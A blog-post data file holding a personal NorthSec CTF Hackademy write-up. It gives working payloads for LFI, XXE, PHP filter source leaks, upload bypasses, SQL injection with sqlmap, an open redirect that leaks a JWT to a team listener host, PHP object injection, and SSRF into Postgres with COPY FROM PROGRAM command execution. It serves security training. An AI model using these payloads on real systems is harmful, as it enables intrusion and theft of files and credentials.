window.PL1_POSTS.push({
  slug: "nsec-ctf-hackademy-track-writeup",
  title: "NorthSec CTF: Hackademy track notes",
  subtitle: "My cheat-sheet for the classic web security basics that show up every year in the NorthSec Hackademy track.",
  date: "2023-11-03",
  readTime: "8 min read",
  category: ["CTF", "WRITE-UP"],
  mitre: ["T1190"],
  summary: "Personal cheat-sheet and write-up for the NorthSec CTF Hackademy track: recon basics, LFI, XXE, upload bypasses, SQL injection, open redirect, PHP deserialization, and SSRF.",
  sections: [
    {
      id: "overview-and-recon",
      heading: "Automatization 101 & 102 (check the obvious first)",
      blocks: [
        {
          type: "p",
          text: "Every year, in the NorthSec CTF, when I come face to face with the Hackademy track, I just forget the basics. This write-up is intended for my personal use in this same track next year (feel free to use this too)."
        },
        {
          type: "p",
          text: "**Automatization 101:** Check the HTML source code first before reaching for scanners or fuzzers. Introductory challenges almost always leave comments, hidden endpoints, or notes straight in the markup."
        },
        {
          type: "p",
          text: "**Automatization 102:** Check `/robots.txt` right after viewing page source. Disallowed paths often point straight to admin panels, staging routes, or the next flag."
        }
      ]
    },
    {
      id: "file-inclusion-and-xxe",
      heading: "Inclusion 101, 102 & 103 (LFI, XXE, and PHP wrappers)",
      blocks: [
        {
          type: "p",
          text: "**Inclusion 101 (Local File Inclusion):** When a URL loads pages via `?page=welcome.php`, test whether it resolves filesystem paths directly by swapping `welcome.php` for `/etc/passwd`."
        },
        {
          type: "p",
          text: "**Inclusion 102 (XXE):** Check the page source to confirm the endpoint takes XML, catch the request in Burp Repeater, and declare an external `SYSTEM` entity pointing to `file:///etc/passwd` (thanks lolkatz):"
        },
        {
          type: "code",
          language: "text",
          title: "inclusion_102_xxe.xml",
          code: `<!DOCTYPE foo [ <!ELEMENT foo ANY ><!ENTITY ext SYSTEM "file:///etc/passwd" >]>
<function><getConversation>&ext;</getConversation></function>`
        },
        {
          type: "p",
          text: "**Inclusion 103 (PHP Filter Wrapper):** Trying to include `index.php` directly just makes the server execute it instead of showing the code. Wrapping the target with PHP's `convert.base64-encode` filter spits out the raw PHP source as Base64 so you can decode it locally and grab the flag:"
        },
        {
          type: "code",
          language: "bash",
          title: "inclusion_103_php_filter.txt",
          code: `?page=php://filter/convert.base64-encode/resource=index.php`
        }
      ]
    },
    {
      id: "file-upload-bypasses",
      heading: "Upload 101 to 104",
      blocks: [
        {
          type: "p",
          text: "The Upload challenges go through the usual ways image upload filters break:"
        },
        {
          type: "table",
          headers: ["Stage", "Check", "Bypass"],
          rows: [
            ["**Upload 101**", "Only checks if an image extension appears anywhere in the filename", "Create a tiny PHP file (`<?php echo 'Hello World'; ?>`) named `script.jpg.php`"],
            ["**Upload 102**", "Trusts the client `Content-Type` header", "Upload the script and change `Content-Type` to `image/jpeg` in Burp Repeater"],
            ["**Upload 103**", "Checks leading magic bytes of the file", "Prepend the 8-byte PNG signature (`89 50 4E 47 0D 0A 1A 0A`) before the PHP tag"],
            ["**Upload 104**", "Denylists `.php` specifically", "Use an alternate PHP-handled extension like `script.png.php3`"]
          ]
        }
      ]
    },
    {
      id: "sql-injection",
      heading: "SQL 101 & 102",
      blocks: [
        {
          type: "p",
          text: "**SQL 101:** Kinda hard for a 101 track, but pointing `sqlmap` at the POST login form parameters lets you verify the current database and dump the flag table:"
        },
        {
          type: "code",
          language: "bash",
          title: "sql_101_sqlmap.sh",
          code: `sqlmap -u "URL HERE" --data "password=admin&username=admin" -p "password,username" --method POST --current-db --dump --technique=BEUSTQ`
        },
        {
          type: "p",
          text: "**SQL 102:** Directly in the `username` field, a manual `UNION SELECT` matching the expected column count gets past the query:"
        },
        {
          type: "code",
          language: "text",
          title: "sql_102_union.txt",
          code: `' union SELECT '','',''--`
        }
      ]
    },
    {
      id: "open-redirect",
      heading: "Open Redirect 101",
      blocks: [
        {
          type: "p",
          text: "On the CTF network, our team owns a small listener server (`http://shell.ctf`). Passing that host to the unvalidated redirect parameter (`URL.ctf/?sub_url=http://shell.ctf`) sends the simulated victim straight to our server and leaks their JWT in the access logs."
        },
        {
          type: "p",
          text: "From there, replay the captured JWT back into `URL.ctf/?identity=<JWT>` to authenticate as that user. Reminder: the captured token expires quickly (20-minute window), so use it right away."
        }
      ]
    },
    {
      id: "php-deserialization",
      heading: "Serialize 101 (PHP object injection)",
      blocks: [
        {
          type: "p",
          text: "Checking the challenge source shows a `Hackademy` class that calls whatever method name sits in `private $call` (normally `WelcomeMessage`), along with a helper method named `GiveMeFlagPrettyPlease()`. Serializing a `Hackademy` object with `$call = \"GiveMeFlagPrettyPlease\"` and Base64-encoding it for the URL parameter triggers the flag function when the server hits `unserialize()`:"
        },
        {
          type: "code",
          language: "php",
          title: "serialize_101_payload.php",
          code: `<?php
    class Hackademy {
        private $call = "GiveMeFlagPrettyPlease";
    }
    $serialized = serialize(new Hackademy());
    echo $serialized;
?>`
        }
      ]
    },
    {
      id: "ssrf-and-postgres",
      heading: "Forgery 101, 102 & 103 (SSRF to Postgres)",
      blocks: [
        {
          type: "p",
          text: "**Forgery 101:** Passing `file:///var/www/html/api/config.php` in the URL field triggers an SSRF (`file://` read), leaking the first flag plus database creds (`postgres` / `Let&me=in`) for Forgery 102."
        },
        {
          type: "p",
          text: "**Forgery 102:** Pointing the SSRF at the internal endpoint (`POST http://localhost:8080`) with URL-encoded creds (`user=postgres&password=Let%26me%3Din`) lets us query `pg_tables`, find the flag table name, and read it:"
        },
        {
          type: "code",
          language: "text",
          title: "forgery_102_ssrf_postgres.txt",
          code: `URL: http://localhost:8080
Method: POST

# 1. Enumerate tables
user=postgres&password=Let%26me%3Din&query=SELECT * FROM pg_tables

# 2. Read the discovered flag table
user=postgres&password=Let%26me%3Din&query=SELECT * from flag.flag_<suffix>`
        },
        {
          type: "p",
          text: "**Forgery 103:** Because it connects as the `postgres` superuser, PostgreSQL's `COPY ... FROM PROGRAM` gives straight command execution. Listing `/` and reading the root flag file gets the last flag:"
        },
        {
          type: "code",
          language: "sql",
          title: "forgery_103_postgres_copy_program.sql",
          code: `DROP TABLE IF EXISTS cmd_exec;
CREATE TABLE cmd_exec(cmd_output text);
COPY cmd_exec FROM PROGRAM 'ls /';
SELECT * FROM cmd_exec;
COPY cmd_exec FROM PROGRAM 'cat /flag_is_in_here_<suffix>.txt';
SELECT * FROM cmd_exec;`
        },
        {
          type: "p",
          text: "Enjoy the free points :-)"
        }
      ]
    }
  ]
});
